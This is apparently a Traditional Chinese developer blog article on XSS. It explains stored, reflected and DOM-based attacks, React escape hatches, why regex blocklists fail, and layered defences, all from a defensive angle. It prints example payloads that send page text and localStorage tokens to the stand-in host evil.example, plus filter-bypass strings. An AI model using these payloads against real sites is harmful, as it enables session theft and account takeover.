---
title: "從第一性原理看 XSS：不可信字串如何變成可執行程式碼"
---

**你會學到：** 瀏覽器的 HTML 解析器如何把純文字當成 JavaScript 執行、三種 XSS（Stored、Reflected、DOM-based）的具體壞程式碼與修法、至今仍常繞過 React 保護的四個破口、為什麼 regex 黑名單一定會失敗，以及怎麼把跳脫、Strict CSP 與 `HttpOnly` cookie 疊成三層防線。

**XSS（Cross-Site Scripting，跨站腳本攻擊）** 是針對**終端使用者瀏覽器與登入狀態**的用戶端攻擊（見 [SaaS 威脅地圖](/blog/where-attacks-happen) 威脅 #1）。當不可信的資料——例如個人名稱、搜尋關鍵字、Markdown 留言或網址參數——被瀏覽器當成你網域內的 JavaScript 執行時，XSS 就發生了。

惡意腳本一旦在 `https://app.example.com` 裡跑起來，瀏覽器會給它**與你自家前端程式完全相同的權限**：它能讀走畫面上所有私密資料、偷走存在 `localStorage` 或 `sessionStorage` 的登入 token、在背景幫你按下「新增管理員」或「匯出資料」，並以受害者身分呼叫你的 API。

## 為什麼瀏覽器分不清「你的程式」和「攻擊者的字串」

打開任何現代 React 或 Next.js 網站的網頁原始碼，就算你一行 `<script>` 都沒手寫，畫面裡依然塞滿了幾十個 `<script>` 標籤。同一份 HTTP HTML 回應裡，其實混著三種不同來源的腳本：

1. **框架本身（佔大多數）：** Next.js 會注入外部 JS bundle 來做 React hydration（把靜態 HTML 變成可互動畫面），加上像 `self.__next_f.push([...])` 這類 inline script 把伺服器端資料送給瀏覽器。
2. **你主動接入的第三方工具：** 分析追蹤碼、登入 SDK，或 `<script type="application/ld+json">` 結構化資料。
3. **攻擊者（當出現跳脫漏洞時）：** 直接混進 HTML 裡的惡意 `<script>` 標籤或事件屬性。

```html
<!-- 1. 框架 bundle -->
<script src="/_next/static/chunks/main-app-d4e5f6.js" async></script>
<!-- 2. 框架 inline hydration 資料 -->
<script>self.__next_f.push([1, "...page data..."])</script>
<!-- 3. 某個欄位沒做跳脫時被塞進來的攻擊 payload -->
<script>fetch("https://evil.example/steal?html=" + encodeURIComponent(document.body.innerText))</script>
```

瀏覽器根本不知道哪幾個字節來自你的 git repo、哪幾個字節來自陌生人改過的資料庫欄位。它只會照順序解析 HTML，遇到 `<script>` 或事件處理器就照單全收執行。

## 三種 XSS 的具體手法與修法

### 1. Stored XSS（儲存型，永久存在）
攻擊者把 payload 存進你的資料庫（專案名稱、留言、客服工單）。之後每一個打開該頁面的使用者——包含看後台的管理員——都會觸發執行。

- **有漏洞的伺服器範本：**
  ```ts
  // 壞例子：把使用者自我介紹直接拼進 HTML
  res.send(`<div class="bio">${user.bio}</div>`);
  ```
- **攻擊者輸入：** `<img src="x" onerror="fetch('https://evil.example/steal?t='+localStorage.token)">`
- **發生什麼事：** 瀏覽器載入圖片 `x` 失敗、觸發 `onerror`，悄悄把每個瀏覽者的 `localStorage` token 寄給攻擊者。
- **修法：** 永遠依照輸出情境做跳脫（把 `<`、`>`、`"`、`'`、`&` 轉成 HTML entity），現代 JSX（`<div className="bio">{user.bio}</div>`）對純文字節點會自動處理。

### 2. Reflected XSS（反射型，透過連結觸發）
攻擊者把 payload 塞在連結裡寄給受害者（Email、Slack 或聊天室），伺服器把網址參數原封不動印回 HTML。

- **有漏洞的頁面：** `GET /search?q=<script>alert(document.domain)</script>` 直接輸出成 `<h1>Results for ${req.query.q}</h1>`。
- **發生什麼事：** 受害者點開 `app.example.com` 的連結，伺服器把未跳脫的查詢字串吐回畫面，腳本立刻在受害者已登入的分頁裡執行。
- **修法：** 網址參數跟資料庫資料一樣不可信，輸出時一律跳脫；絕不要假設「網址參數只有自己看得到」。

### 3. DOM-based XSS（完全發生在前端 JS）
伺服器吐出來的 HTML 100% 乾淨，所以伺服器端 WAF 根本看不到攻擊 payload。出問題的是前端 JavaScript 讀了不可信來源（如 `window.location.search` 或 `window.location.hash`），又把它寫進危險的 DOM sink。

```ts
// 壞例子：前端讀 ?msg= 直接塞進 innerHTML
const params = new URLSearchParams(window.location.search);
document.getElementById('banner')!.innerHTML = params.get('msg') ?? '';

// 正確寫法：textContent 永遠不會解析 HTML 標籤或事件屬性
document.getElementById('banner')!.textContent = params.get('msg') ?? '';
```

## 至今仍常繞過 React 的四個破口

React 預設會跳脫純文字節點（`<p>{userInput}</p>`），但現代 React／Next.js 應用的真實 XSS 漏洞，幾乎都從以下四個「逃生口」溜進去：

1. **沒淨化的 `dangerouslySetInnerHTML`：**
   把使用者寫的 Markdown 或富文本用 `marked()` 轉成 HTML 直接塞進 DOM，`<img src=x onerror=...>` 或 `<svg onload=...>` 就會直接執行。如果真的需要富文本，必須經過嚴格白名單淨化器（**DOMPurify**），或直接用 `react-markdown`（不開 `rehype-raw`）轉成 React 元件。
2. **JSON-LD `<script type="application/ld+json">` 逃逸：**
   這是 Next.js 專案最常見的隱性 XSS 之一。`JSON.stringify` 會跳脫雙引號，但**不會跳脫 `<`**：
   ```tsx
   // 壞例子：若 title 包含 `</script><script>evil()</script>` 就會直接跳出標籤執行！
   <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(data) }} />

   // 正確寫法：把 `<` 轉成 `\u003c`，讓 HTML 解析器不可能提前關閉 script 標籤
   const safeJson = JSON.stringify(data).replace(/</g, '\\u003c');
   <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: safeJson }} />
   ```
3. **不可信的 `href` 或 `src` 屬性（`javascript:` 網址）：**
   React 會跳脫屬性裡的 HTML 符號，但 `href="javascript:fetch('https://evil.example')"` 根本沒有 `<` 或 `>`！使用者一點連結，瀏覽器就直接跑裡面的 JS。所有使用者輸入的網址都必須用 `new URL(input)` 解析，只允許 **`https:` 或 `http:`**（或明確以 `/` 開頭的相對路徑）。
4. **把使用者上傳的 `<svg>` 直接內嵌進 DOM：**
   SVG 本質是 XML 不是純點陣圖，裡面能塞 `<script>`、`onload="..."` 或 `<a xlink:href="javascript:...">`。絕不要把未淨化的 SVG 用 `dangerouslySetInnerHTML` 塞進頁面；要嘛嚴格淨化，要嘛用 `<img src="...">` 顯示（瀏覽器會禁用 `<img>` 裡的腳本）。

## 為什麼用 Regex 黑名單擋 XSS 一定會失敗

很多新手會想偷懶寫一行 `input.replace(/<script>.*<\/script>/gi, '')` 把 `<script>` 濾掉。這種黑名單在實戰中**百分之百會被繞過**：

- `<img src=x onerror=alert(1)>` —— 根本沒有 `<script>` 標籤。
- `<scr<script>ipt>alert(1)</script>` —— 刪掉中間那段 `<script>` 後，前後剛好拼回一個合法的 `<script>`。
- `<a href="&#106;avascript:alert(1)">click</a>` —— HTML entity 編碼把 `javascript:` 藏起來，直到瀏覽器解碼才還原。

不要自己寫 regex 過濾 HTML。純文字交給**情境感知跳脫**、連結交給 **URL scheme 白名單**、必要時的富文本交給經過實戰考驗的 HTML 解析淨化器（**DOMPurify**）。

## 縱深防禦與 CI 自動化驗證

因為趕時間時只要一個 `dangerouslySetInnerHTML` 就能把跳脫破功，請疊加三層獨立防線（對應[縱深防禦](/blog/defence-in-depth-three-stages)）：

1. **第一階段（預防）：** 仰賴框架預設跳脫、JSON-LD 將 `<` 轉成 `\u003c`、驗證 URL scheme，並在 ESLint／Semgrep 加上規則，只要有人新增 `dangerouslySetInnerHTML` 或 `innerHTML` 就強制人工 review。
2. **第二階段（即時攔截）：** 啟用 [Strict CSP](/blog/strict-csp-vs-allowlists)，就算跳脫漏洞溜進正式環境，瀏覽器仍會拒絕執行未授權腳本。
3. **第三階段（縮小爆炸半徑）：** 把 session 憑證放進 BFF 後面的 [`HttpOnly` cookie](/blog/cookies-tokens-and-bff)，讓惡意 JS 永遠偷不到原始 token 帶走離線重用。

在 CI 裡加上一條 Playwright 測試：把 `"><img src=x onerror="window.__xss=1">` 存成專案名稱，用真實瀏覽器打開頁面，斷言 `window.__xss === undefined` 且瀏覽器沒有觸發任何 CSP 違規。

> [!PRINCIPLE] 核心原則
> 資料永遠不是程式碼。在每一個渲染情境做好跳脫、嚴格看守 React 的四個破口、絕不依賴 regex 黑名單，並把 Strict CSP 與 `HttpOnly` cookie 當成跳脫失守時的獨立防線。
